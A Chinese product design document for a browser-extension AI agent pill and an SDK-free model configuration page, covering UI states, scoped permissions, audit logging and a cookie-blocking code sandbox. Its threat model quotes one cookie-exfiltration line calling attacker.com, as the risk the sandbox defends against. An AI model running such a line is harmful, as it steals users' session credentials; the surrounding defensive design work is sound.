# 需求：页面浮动 AGENT 小药丸与后台模型接入（In-Page Agent Pill & Model Channel Hub）

> **状态**：全流程闭环评审通过（CLOSED-LOOP ARCHITECTURE / ACTIVE）  
> **修订时间**：2026-11-23  
> **分支**：`feature/agent-command-palette`  
> **参考对标**：`/Users/davidjones/Develop/ops/apps/yggdrasil`
>
> - 小药丸对标：`components/git/agent/GitAgentBar.tsx`、`GitAgentQuickCard.tsx`
> - 模型接入后台对标：`app/(workspace)/settings/models/`、`components/git/agent/settings/ModelChannelSection.tsx`、`ModelChannelEditor.tsx`、`lib/agent/openapi-client.ts`
>   **关联模块**：
> - 页面 UI：`preset/src/ui/agent-pill/`
> - 懒加载打包：`preset/src/entry-ui.ts`、`preset/vite.ui.config.ts`
> - 模型接入后台：Web 端 `app/settings/models/` + 扩展端 `admin.html#models`
> - 纯 OpenAPI 驱动：`shared/agent/openapi-client.ts`、`shared/agent/model-profiles.ts`（**严禁引入第三方 AI SDK**）
> - 通信桥接：`extension/src/page/gm-bridge.ts`、`extension/src/bridge/`
> - 权限与安全：`shared/agent/agent-permission.ts`、`shared/agent/sensitive-filter.ts`
> - 现存命令面板：`preset/src/ui/command-palette/`（保持独立共存）

---

## 1. 目标与定位

### 1.1 背景与现状痛点

1. **现有 Command Palette（双击 ` 呼出）仅为静态搜索器**：目前只能根据静态标题/关键词执行固定函数，无法进行自然语言理解与交互。
2. **Side Panel Agent 缺乏沉浸感**：现有的 Agent 位于 Chrome 原生侧边栏，将用户的视觉焦点强行拽离网页操作主体，无法形成“边看网页边与页面协同”的直接反馈感。
3. **模型配置缺乏统一管理后台**：现有扩展中模型配置固定在 Sidepanel 弹窗的小表单中，缺乏像 Yggdrasil 那样完善的多渠道管理（添加 DeepSeek / Qwen / Claude / 本地 Ollama 等不同平台模型渠道）、连通性测试与模型黑白名单过滤。
4. **辅助开发与管理手段割裂**：开发者在页面上编写测试逻辑、调整样式、抓取 DOM、排查脚本报错、管理扩展配置时，往往依赖 DevTools Console 手动敲代码或在多个 Admin 页面来回切换。

### 1.2 核心目标

- **暂不完全代替 Command Palette**：原有的双击 `` ` `` / `Cmd+Shift+P` Command Palette 保持原有逻辑独立运行，各司其职。
- **推出独立的“页面浮动 AGENT 小药丸”（Agent Pill）**：深度参考 `yggdrasil` 项目中的 `GitAgentBar` 与 `GitAgentQuickCard` 设计，打造高交互质感的四级渐进式悬浮组件。
- **后台新增对标 Yggdrasil 的“模型接入页面”（Model Channel Hub）**：
  - 支持多平台模型渠道配置（OpenAI、Anthropic、Gemini、DeepSeek、Ollama、自建网关等）；
  - **核心铁律：仅允许以标准 OpenAPI / REST 协议接入，严禁使用任何第三方厂商 SDK（Zero-SDK 架构）**。
- **两大核心安全能力支撑**：
  1. **控制扩展中一切能力**：涵盖脚本管理、脚本改写、脚本运行、扩展配置管理等全量能力；配备严格的授权弹窗机制与**仅限本次 Agent 运行生效的「允许所有操作」模式**（与 Script 权限物理隔离，全量审计记录）。
  2. **操作当前页面内容与安全沙箱**：感知页面 WebMCP 工具与 DOM 节点，就地运行命令与 JS 代码；**在入参时由机器强制过滤敏感信息（严禁读取 Cookie、Token 等），账号密码表单严格实行“只填不读”原则**。

---

## 2. 交互形态与状态机（参考 Yggdrasil）

组件包含四级形态，构成完整闭环：

```mermaid
stateDiagram-v2
    [*] --> MiniPill: 页面加载 / 浮动显示
    MiniPill --> ExpandedBar: 点击药丸 / 快捷键 (⌘J)
    ExpandedBar --> MiniPill: ESC / 失焦 / 点击外部 / 点击收起按钮
    ExpandedBar --> QuickAnswerCard: 提交 Prompt / 回车发送
    QuickAnswerCard --> ExpandedBar: 继续输入追问
    QuickAnswerCard --> MiniPill: 最小化到药丸 (LuMinus)
    QuickAnswerCard --> [*]: 关闭 (LuX)
    QuickAnswerCard --> DockedSidePanel: 点击 Dock 按钮 (打开 Chrome 原生侧栏)
```

### 2.1 状态 1：Collapsed Mini Pill（折叠小药丸）

- **尺寸与外观**：约 `132px × 40px`，`rounded-full` 圆角胶囊，毛玻璃背景（`backdrop-blur-md`）、高亮细边框与悬浮阴影。
- **默认停靠**：屏幕底部居中（`bottom: 20px; left: 50%; transform: translateX(-50%)`）。
- **拖拽与吸附交互**：
  - 左侧 Agent 图标作为**拖拽手柄**（`cursor-grab / cursor-grabbing`，利用 PointerCapture 监听拖拽）。
  - 支持拖拽至视口任意区域，松手后限制在视口边界内（padding 12px）。
  - **边缘/原点吸附**：若拖动至底部中点附近，松手带弹性平滑吸附回归默认位置。
  - **双击手柄复位**：双击图标手柄，立即平滑动画回到底部居中。
  - **位置持久化**：自定义拖拽位置自动保存至 `localStorage`（如 `vws.agent.pill-pos.v1`）。
- **动效细节**：初次载入时图标滑入 + 打字机动画渐显文本；有未查看结果时右上角脉冲红点。

### 2.2 状态 2：Expanded Bar（展开输入条）

- **触发方式**：点击折叠药丸、或按下全局快捷键（默认 `⌘J / Ctrl+J`，可配置）。
- **展开动效**：宽度从 `132px` 平滑延展至 `min(90vw, 520px)`，同时淡入输入框与操作控件。
- **功能组成**：
  - **收起按钮**：左侧图标切换为收起态，点击平滑折叠回小药丸。
  - **Prompt 输入框**：自动获得焦点，支持输入自然语言指令。
  - **单次运行放行开关 (Allow All for this run)**：提供可选勾选/快捷切换图标（默认关闭），显式提示是否开启本次全权放行。
  - **快捷模型切换 Popover**：直接下拉选择在后台配置好的模型项目（从当前 Active Profile 及其模型列表中选）。
  - **历史答复还原按钮（Sparkles 图标）**：点击可就地重新呼出上一轮的 Quick Card。
  - **发送按钮**：回车或点击发送，处理中展示 Spinner。

### 2.3 状态 3：Quick Answer Card（浮动即时答复卡）

- **位置与规格**：悬浮在输入条正上方（`bottom: calc(20px + 48px)`），尺寸 `min(90vw, 520px)`，最大高度 `380px`。
- **顶部操作栏（Header）**：
  - 标题与阶段状态（如：“思考中...”、“调用工具: `execute_script`...”）。
  - **放行审计徽标**：若本次开启了 Allow All，展示带有放行条目计数的审计小标（如 `⚡ 已放行 2 项操作`，点击可查看清单）。
  - **Dock Right 图标**：一键推进至 Chrome 原生侧边栏（调用 `GME_openAgentSidePanel()`），在侧栏中继续沉浸式深度多轮会话。
  - **Minimize to Pill 图标**：平滑压缩收起到底部药丸，不丢失生成内容。
  - **Close 图标**：关闭卡片。
- **卡片内容区（Body）**：
  - **流式 Markdown 输出**：支持代码块、表格、列表。
  - **代码执行卡片（Live Code Runner）**：当 Agent 编写了代码逻辑时，卡片内高亮显示代码，并带有「▶ 在本页运行」、「↩ 撤销修改」、「💾 保存为脚本」操作按钮。
  - **工具调用与审计卡片**：展示调用参数、执行结果及放行审计明细折叠面板。

### 2.4 状态 4：Docked Side Panel（原生侧栏深度协作）

- 当用户需要长篇分析、查阅漫长历史对话时，点击 Quick Card 的 `Dock Right` 按钮，直接平滑唤起 Chrome 扩展侧栏（`MmSidepanelApp`），同步当前会话上下文。

---

## 3. 后台模型接入页面（对标 Yggdrasil，纯 OpenAPI 架构）

用户明确要求：**“后台需要跟 Yggdrasil 一样，添加一个模型接入页面，通过这个页面可以接入不同平台的模型，应该只能以 OPENAPI 的形式接入了，不能用 SDK”**。

```mermaid
graph LR
    subgraph AdminUI["模型接入管理后台 (对标 Yggdrasil)"]
        L[模型渠道列表: 查看多渠道配置与当前激活渠道]
        E[编辑/新增渠道: BaseURL, APIKey, 默认模型]
        F[模型过滤: 黑名单 / 白名单过滤规则]
        T[连通性测试: Ping 接口 & 测算延迟 ms]
    end

    subgraph ZeroSDK["纯 OpenAPI / REST 运行时 (Zero-SDK)"]
        F1[标准 fetch POST /chat/completions]
        F2[标准 SSE 流式 text/event-stream 解析器]
        F3[标准 tools & tool_calls JSON 协议]
        F4[绝无第三方厂商 npm SDK 依赖]
    end

    AdminUI --> ZeroSDK
```

### 3.1 页面落点与双端协同

1. **Web 端管理页**：位于 `app/settings/models/`（路由结构对齐 Yggdrasil：`page.tsx` 列表页、`new/page.tsx` 新增页、`[id]/page.tsx` 编辑页）。
2. **Chrome 扩展端管理页**：在 `extension/src/ui/admin/` 增加 `Models` 标签（`admin.html#models`），导航与 Servers、Scripts 并列。
3. **数据结构与同步**：
   - 渠道配置（`AgentModelProfile[]`）持久化存储于 `chrome.storage.local`（权威主源）与 `localStorage`，经由 Bridge 实时双向同步。
   - 内存安全策略：API Key 在展示时进行掩码（Masking），支持就地快速清空重输。

### 3.2 预设平台与自定义配置（OpenAPI Presets）

| 平台预设                       | 预设 Base URL                                      | 默认模型推荐                          | 认证方式       | 协议标准                        |
| :----------------------------- | :------------------------------------------------- | :------------------------------------ | :------------- | :------------------------------ |
| **DeepSeek (OpenAPI)**         | `https://api.deepseek.com/v1`                      | `deepseek-chat` / `deepseek-reasoner` | Bearer Token   | OpenAI 标准 Chat Completions    |
| **OpenAI (OpenAPI)**           | `https://api.openai.com/v1`                        | `gpt-4o-mini` / `gpt-4o` / `o3-mini`  | Bearer Token   | OpenAI 标准 Chat Completions    |
| **Anthropic Claude (OpenAPI)** | `https://api.anthropic.com/v1`                     | `claude-3-5-sonnet-20241022`          | `x-api-key`    | Anthropic Messages REST API     |
| **Google Gemini (OpenAPI)**    | `https://generativelanguage.googleapis.com/v1beta` | `gemini-2.5-flash` / `gemini-2.5-pro` | query / header | Gemini REST generateContent     |
| **Ollama (Local OpenAPI)**     | `http://localhost:11434/v1`                        | `qwen2.5-coder` / `deepseek-r1`       | 无 / 自定义    | OpenAI 兼容接口                 |
| **Custom OpenAPI / Gateway**   | 用户自定义网关 URL                                 | 用户自定义                            | 自定义 Header  | 标准 OpenAI `/chat/completions` |

### 3.3 严格的“纯 OpenAPI / Zero-SDK”实现规范

- **禁止项**：**严禁在代码中 `npm install` 或 `import` 任何厂商 SDK**（如 `@google/genai`、`@google/generative-ai`、`openai`、`@anthropic-ai/sdk` 等）。
- **统一轻量客户端**（`shared/agent/openapi-client.ts`）：直接使用平台原生 `fetch()` 发起 HTTP 请求。
- **流式解析器（Streaming Parser）**：使用原生 `ReadableStreamDefaultReader` + UTF-8 解码器，按行解析 `data: {...}`，遇到 `[DONE]` 正常收拢。
- **函数调用（Tool Calling）**：严格遵循 OpenAPI 标准 JSON Schema，工具定义以 `{ type: 'function', function: { name, description, parameters } }` 格式传输，响应解析 `tool_calls: [{ id, function: { name, arguments } }]`。
- **连通性测试（Test Connection）**：向配置的端点发送 1 token 探针请求，测算网络延迟（`latencyMs`），成功显示绿色毫秒数，失败回显具体 HTTP 状态码与服务端错误信息。
- **模型黑白名单过滤（Model Filtering）**：支持为不同渠道配置黑白名单，前端下拉自动生效。

---

## 4. 两大核心安全能力与页面沙箱

### 4.1 核心能力一：控制插件中一切能力（Extension Control & Permission System）

1. **控制全量范围**：
   - **脚本管理**：查询列表（`scripts_list`）、查看代码与元数据（`scripts_get`）、切换开关（`scripts_toggle`）、删除（`scripts_delete`）、创建（`scripts_create`）。
   - **脚本改写**：代码逻辑改写（`scripts_upsert`）、更新 `@match` / `@run-at` / 版本号、触发 OTA 发布检查。
   - **脚本运行**：在当前页手动触发已注册脚本（`script_run_manual`）、运行即时测试代码（`live_execute_script`）。
   - **配置管理**：读写扩展设置（`config_get` / `config_update`）、切换 Service、调整 DNR / CSP 规则、配置模型 API Key 与激活渠道。
2. **专属授权与隔离设计**：
   - **默认弹窗授权**：任何写操作或配置变更，默认必须弹出标准授权弹窗（Permission Modal）。
   - **单次运行放行模式（Allow All for this run）**：
     - 用户在输入条上显式勾选开启，**默认关闭**；
     - **生命周期严格限制在本次 Prompt 触发的当前运行回合**，完成后自动复位；
     - **与 SCRIPT 权限严格物理隔离**：绝不污染也不写入常规用户脚本的持久化权限注册表（`ScriptPermissionRegistry`），普通脚本日常运行依然需正常走权限申请；
     - **全量审计日志**：自动记录本次放行的所有操作（时间戳、操作类型、目标资源、参数、状态），并在 Quick Card 与 `DebugLogStore` 中提供完整追溯。

### 4.2 核心能力二：操作页面内容与敏感信息机器过滤（Page Content & Sensitive Data Boundary）

1. **页面操作能力**：
   - 获取页面内所有 WebMCP 业务工具（`GME_registerWebMcpTool` 注册）与原生工具（`vws.page.*`）；
   - 获取页面 DOM 节点、文本大纲与无障碍树；
   - 在当前页面环境中直接运行命令 JS 逻辑。
2. **敏感信息机器级入参过滤**：
   - **严禁获取 Cookie 与凭据**：在数据离开网页、作为 tool input 组装时，由机器过滤引擎（`sensitive-filter.ts`）强制阻断 `document.cookie`，剔除 LocalStorage / SessionStorage 中的 JWT、Auth Token 等凭据。
   - **账号密码表单“只填不读”原则 (Write-Only for Credentials)**：
     - **严禁读取**：`input[type="password"]`、带密码属性输入框、信用卡号、CVV 的值在快照与读取时强制掩码为 `[PROTECTED_PASSWORD]` 或直接剔除，Agent 绝无可能读取现有密码；
     - **允许填写**：用户可指令 Agent 执行表单自动录入，Agent 可调用 `vws.page.fill` 写入指定参数。

---

## 5. 关键技术闭环与防漏设计 (Critical Technical Closures)

为保证全流程 100% 闭环无死角，特针对以下 6 个易漏边界建立严密的技术闭环机制：

```mermaid
flowchart TD
    subgraph Loop1["闭环 1: 跨域存储同步"]
        WebAdmin[Web 端后台 /settings/models] <-->|web-install-bridge 握手| ExtStorage[(chrome.storage.local)]
        ExtStorage <-->|content-bridge| InPagePill[In-Page Agent Pill]
    end

    subgraph Loop2["闭环 2: 动态代码执行沙箱"]
        JSCode[Agent 生成的 JS 代码] --> SandboxProxy[执行沙箱: 局部 Proxy 遮蔽 document.cookie]
        SandboxProxy --> EgressFilter[输出过滤: 强制正则脱敏 console.log 与返回值]
        EgressFilter --> AgentObservation[送回 Agent Loop]
    end

    subgraph Loop3["闭环 3: 授权挂起与超时熔断"]
        ToolCall[敏感写操作 Tool Call] --> CheckAllow{Allow All 开启?}
        CheckAllow -- 是 --> ExecTool[直接执行 + 记录审计日志]
        CheckAllow -- 否 --> SuspendLoop[挂起 Agent Loop]
        SuspendLoop --> ShowModal[弹出 In-Page PermissionModal]
        ShowModal -->|用户允许| ExecTool
        ShowModal -->|用户拒绝 / 60s超时| RejectTool[返回拒绝错误, Agent 友好说明]
    end

    subgraph Loop4["闭环 4: 页面修改副作用一键撤销"]
        RunJS[运行页面修改脚本] --> TagDOM[自动标记 data-vws-agent-element]
        TagDOM --> UndoCard[Quick Card 显示 ↩ 撤销按钮]
        UndoCard --> CleanDOM[一键清除注入样式与 DOM 节点]
    end
```

### 闭环 1：模型配置跨源同步闭环 (Storage Synchronization Loop & Onboarding)

- **痛点/漏项**：用户在 Web 端配好了模型，在第三方网页（如 `github.com`）呼出小药丸时受同源策略限制无法读取 Web 的 `localStorage`。
- **闭环方案**：
  1. **以 `chrome.storage.local` 作为唯一权威真相源（Single Source of Truth）**。
  2. Web 后台在保存模型配置时，调用现有的 `web-install-bridge.ts` 通过 `window.postMessage` 握手向 Chrome 扩展同步；
  3. 任何网页上的 In-Page Agent Pill 通过 `content-bridge` 从 Background 读取配置；
  4. **零配置空态引导（Onboarding Empty State）**：若用户首次使用未配置任何模型，输入条上显示高亮提示「⚠️ 请先接入模型」，点击一键唤起模型接入后台，杜绝未配置时调用的崩溃。

### 闭环 2：动态代码执行沙箱与外发屏蔽闭环 (Execution Sandbox Egress & Cookie Mocking)

- **痛点/漏项**：仅在入参时过滤不能防止 Agent 自行生成的 JS 代码内部自发执行 `fetch('attacker.com?c=' + document.cookie)`。
- **闭环方案**：
  1. **执行上下文 Proxy 遮蔽**：在 `live-code-runner.ts` 的沙箱作用域内，局部重写 `document` 访问器，访问 `document.cookie` 强制返回 `""`；
  2. **网络拦截告警**：禁止在即时测试脚本中向第三方未知外域发送网络凭据；
  3. **输出端双向脱敏（Egress Redaction）**：捕获的所有 `console.log` 和脚本返回值，在组装成 Observation 前，强制经过 `sensitive-filter.ts` 进行二次脱敏。

### 闭环 3：Agent 专属 Allow All 单次生命周期与自动重置闭环 (Allow All Lifecycle & Reset)

- **痛点/漏项**：“仅限本次允许”的起止点模糊，多轮追问或刷新页面容易状态残留。
- **闭环方案**：
  1. **明确生命周期**：
     - **Start**：用户在输入框勾选 `⚡ 允许本次所有操作` 并点击发送；
     - **Active**：本次 Prompt 触发的当前这一轮多轮 Tool Calling Loop 期间；
     - **Reset**：当 Agent 生成结束（`done`）、发生报错（`error`）、用户点击终止（`abort`）或网页卸载（`beforeunload`）时，**标志位自动复位为 `false`**；
  2. **追问原则**：后续输入框重置为默认关闭状态，绝不跨轮次继承。

### 闭环 4：交互式挂起授权与超时熔断闭环 (Interactive Suspension, Prompt & Timeout)

- **痛点/漏项**：未开启 Allow All 时，Tool 执行中途弹窗，`agent-loop.ts` 必须支持异步挂起。
- **闭环方案**：
  1. **循环挂起机制**：Tool 执行器遇到高危操作时，返回挂起的 Promise，并触发调用 `extension/src/bridge/permission-modal.ts`（`vws-permission-modal-host`）；
  2. **决策恢复与超时**：
     - 用户点击「允许」➔ Promise resolve，Tool 正常执行，Agent Loop 继续；
     - 用户点击「拒绝」➔ Promise 返回 `{ ok: false, error: 'User denied authorization' }`，Agent 友好解释并停止该动作；
     - **60 秒超时熔断**：若用户 60 秒内未作决策，自动按拒绝处理，防止 Agent 永久死锁。

### 闭环 5：页面就地修改的一键撤销与副作用清理闭环 (Rollback, Tagging & Undo Loop)

- **痛点/漏项**：Agent 写的 JS 插入了样式或改变了 DOM，如果效果不好用户无法恢复，不得不刷新网页导致表单状态丢失。
- **闭环方案**：
  1. **注入元素标记**：Agent 生成的动态样式 `<style>` 或新增 DOM 节点自动打上 `data-vws-agent-element="true"` 属性与生成时间戳批次号；
  2. **Quick Card 一键撤销**：执行成功后卡片显示「↩ 撤销（Undo）」按钮，点击自动遍历并移除所有带标记的注入节点，恢复页面初始结构。

### 闭环 6：纯油猴（无扩展）环境的能力降级矩阵闭环 (Feature Degradation Matrix)

- **闭环方案**：明确定义环境兼容性矩阵，防止在未装扩展时调用未定义 API：

| 能力模块                   | Chrome 扩展环境                | 纯 Tampermonkey / 油猴环境               |
| :------------------------- | :----------------------------- | :--------------------------------------- |
| **页面 DOM 感知与操作**    | ✅ 完全支持                    | ✅ 完全支持                              |
| **就地代码运行与撤销**     | ✅ 完全支持                    | ✅ 完全支持                              |
| **Gist 脚本管理与改写**    | ✅ 通过 Background 代理        | ✅ 通过 Web REST API (`/api/v1/scripts`) |
| **后台模型接入与同步**     | ✅ `chrome.storage.local` 同步 | ✅ `GM_setValue` / Web 账户同步          |
| **扩展配置管理 (DNR/CSP)** | ✅ 完全支持                    | ➖ 优雅隐藏，提示需配合扩展使用          |

---

## 6. 架构与模块清单

```text
shared/
├── agent/
│   ├── openapi-client.ts         # 纯 OpenAPI / fetch 实现的轻量大模型客户端 (Zero-SDK)
│   ├── model-profiles.ts         # 模型渠道项目数据结构、预设列表与序列化
│   ├── model-filter.ts           # 模型黑白名单规则引擎与冲突检测
│   ├── agent-permission.ts       # Agent 专属单次放行模式、审计日志结构
│   ├── sensitive-filter.ts       # 机器级入参脱敏引擎 (Cookie/密码/Token过滤)
│   ├── agent-loop.ts             # 抽离自 sidepanel 的通用多轮循环引擎
│   └── agent-types.ts            # 通用消息与配置类型

app/ (Web 后台)
└── settings/
    └── models/
        ├── page.tsx              # 模型接入项目列表 (对标 Yggdrasil ModelChannelSection)
        ├── new/page.tsx          # 新增模型渠道
        └── [id]/page.tsx         # 编辑模型渠道 (对标 Yggdrasil ModelChannelEditor)

extension/src/
├── ui/
│   ├── admin/
│   │   ├── mm-admin-tabs.ts      # 导航栏新增 Models 标签 (#models)
│   │   └── mm-admin-models.ts    # 扩展 Admin 内嵌的模型接入管理面板
│   └── sidepanel/
│       └── (复用 shared/agent/openapi-client)
└── shell/webmcp/
    └── page-tools/
        └── page-controller-adapter.ts # snapshot/outline 敏感字段脱敏与“只填不读”

preset/src/ui/
└── agent-pill/
    ├── agent-pill-element.ts     # <vws-agent-pill> Web Component 根容器
    ├── agent-pill-view.ts        # Mini Pill 与 Expanded Bar (集成快速模型切换与 Allow All 开关)
    ├── agent-quick-card.ts       # Quick Answer Card (集成审计卡片与代码运行器)
    ├── live-code-runner.ts       # 本页代码执行沙箱、Cookie 屏蔽与自愈撤销
    └── agent-pill.css            # 独立隔离样式与动效
```

---

## 7. 分阶段实施里程碑（Milestones）

- [ ] **Phase 1: 纯 OpenAPI 客户端与模型渠道底层（Zero-SDK Foundation）**
  - 构建 `shared/agent/openapi-client.ts`，基于标准 `fetch` 实现 completions、SSE 流式解析与 connection test。
  - 构建 `shared/agent/model-profiles.ts` 与 `model-filter.ts`，支持多渠道配置与黑白名单。
- [ ] **Phase 2: 后台模型接入管理页面（Web + Extension Admin）**
  - 构建 `app/settings/models/` Web 后台（对标 Yggdrasil：渠道列表、渠道配置表单、连通性探测器）。
  - 在扩展 `admin.html#models` 中同步集成模型管理 Tab。
- [ ] **Phase 3: 敏感信息入参过滤与沙箱安全（Ingestion-Time Defense & Sandbox Shield）**
  - 实现 `shared/agent/sensitive-filter.ts`，拦截 `document.cookie`、Token，实施密码表单“只填不读”。
  - 研发沙箱内部 Proxy 屏蔽与输出脱敏，杜绝恶意 JS 外发 Cookie。
  - 接入 `page-controller-adapter.ts`，保证快照数据绝对纯净。
- [ ] **Phase 4: Agent 专属权限与全量审计系统（Scoped Allow All & Audit）**
  - 实现 `shared/agent/agent-permission.ts`，提供仅限单次运行有效的 Allow All 模式。
  - 严密物理隔离常规 `ScriptPermissionRegistry`。
  - 实现授权弹窗异步挂起与 60s 超时熔断机制，接入全量审计日志。
- [ ] **Phase 5: 页面小药丸 UI 与 Live Code Runner 闭环**
  - 构建 `preset/src/ui/agent-pill/`（Mini Pill 拖拽吸附、Expanded Bar、Quick Answer Card）。
  - 实现就地代码生成、运行预览、元素标记、一键撤销（Undo）、报错自愈与一键沉淀为 Gist 脚本。
